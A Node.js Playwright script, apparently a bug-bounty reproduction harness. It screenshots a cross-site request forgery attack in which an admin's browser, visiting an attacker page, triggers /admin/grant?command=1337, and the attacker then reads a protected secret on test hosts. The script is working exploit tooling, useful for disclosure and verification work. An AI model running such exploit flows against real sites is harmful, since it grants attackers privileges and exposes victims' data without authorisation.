const crypto = require("node:crypto");
const fs = require("node:fs");
const path = require("node:path");
const { chromium } = require("playwright");

const [victimBase, attackerBase, outputDirectory] = process.argv.slice(2);
if (!victimBase || !attackerBase || !outputDirectory) {
  throw new Error("usage: node capture.cjs VICTIM_BASE ATTACKER_BASE OUTPUT_DIR");
}

(async () => {
  fs.mkdirSync(outputDirectory, { recursive: true });

  const browser = await chromium.launch({ headless: true });
  const attackerContext = await browser.newContext({ viewport: { width: 1280, height: 720 } });
  const adminContext = await browser.newContext({ viewport: { width: 1280, height: 720 } });
  const attackerPage = await attackerContext.newPage();
  const adminPage = await adminContext.newPage();
  const observations = [];

  async function capture(page, name) {
    const file = path.join(outputDirectory, name);
    await page.screenshot({ path: file, fullPage: true });
    const bytes = fs.readFileSync(file);
    observations.push({
      file: name,
      url: page.url(),
      title: await page.title(),
      text: (await page.locator("body").innerText()).trim(),
      sha256: crypto.createHash("sha256").update(bytes).digest("hex"),
    });
  }

  try {
    await attackerPage.goto(`${victimBase}/login/bbounty%40test.com`);
    await attackerPage.goto(`${victimBase}/protected`);
    await capture(attackerPage, "01-start.png");

    await adminPage.goto(`${victimBase}/login/ops%40corp.test`);
    await Promise.all([
      adminPage.waitForURL(/\/admin\/grant\?command=1337$/, { timeout: 15_000 }),
      adminPage.goto(`${attackerBase}/attack`),
    ]);
    await adminPage.getByRole("heading", { name: "Authorization updated" }).waitFor();
    await capture(adminPage, "02-exploit.png");

    await attackerPage.goto(`${victimBase}/protected`);
    await attackerPage.getByText("Orbit!2026#", { exact: true }).waitFor();
    await capture(attackerPage, "03-result.png");
  } finally {
    await browser.close();
  }

  console.log(JSON.stringify(observations, null, 2));
})().catch(error => {
  console.error(error);
  process.exitCode = 1;
});
